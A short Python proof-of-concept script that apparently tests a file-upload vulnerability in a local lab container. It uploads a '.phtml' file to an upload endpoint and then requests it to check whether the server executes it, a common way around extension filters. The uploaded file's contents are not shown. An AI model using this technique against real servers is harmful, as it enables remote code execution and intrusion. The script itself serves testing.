"""Upload a harmless PHP proof file to the isolated local container."""
from pathlib import Path
import requests
BASE='http://127.0.0.1:8018/upload.php'
if __name__=='__main__':
    proof=Path(__file__).with_name('proof.phtml')
    with proof.open('rb') as f:
        r=requests.post(BASE,files={'file':('proof.phtml',f,'application/octet-stream')},timeout=5)
    print(f'upload: HTTP {r.status_code} {r.text}')
    if r.ok:
        r=requests.get('http://127.0.0.1:8018/uploads/proof.phtml',timeout=5)
        print(f'execution proof: HTTP {r.status_code} {r.text}')
